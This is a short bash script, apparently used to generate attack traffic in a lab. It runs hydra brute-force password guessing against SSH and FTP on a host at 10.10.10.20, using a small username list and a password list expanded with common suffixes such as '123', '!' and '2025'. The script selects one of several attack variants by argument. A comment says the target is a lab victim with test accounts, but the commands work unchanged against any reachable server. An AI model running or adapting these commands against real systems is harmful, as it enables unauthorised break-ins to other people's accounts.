#!/bin/bash
# S3 BruteForce on the lab victim's SSH / FTP only (local test accounts). $1 = variant
T=10.10.10.20
printf "admin\nroot\nuser\n" > /tmp/users.txt   # small user set keeps the run short while still a real attack
# wider list for variants 3-4: common suffix mutations of the base list
for p in $(cat /opt/passwords.txt); do for s in "" 1 12 123 ! 2024 2025 @1; do echo "$p$s"; done; done > /tmp/big.txt
case "$1" in
  1) hydra -L /tmp/users.txt -P /opt/passwords.txt -t 8 -W 1 -f ssh://$T ;;
  2) hydra -L /tmp/users.txt -P /opt/passwords.txt -t 8 ftp://$T ;;
  3) hydra -L /tmp/users.txt -P /tmp/big.txt -t 4 ssh://$T ;;
  4) hydra -L /tmp/users.txt -P /tmp/big.txt -t 16 ftp://$T ;;
  *) hydra -l admin -P /opt/passwords.txt -t 8 ftp://$T; hydra -l alice -P /opt/passwords.txt -t 8 -f ssh://$T ;;
esac
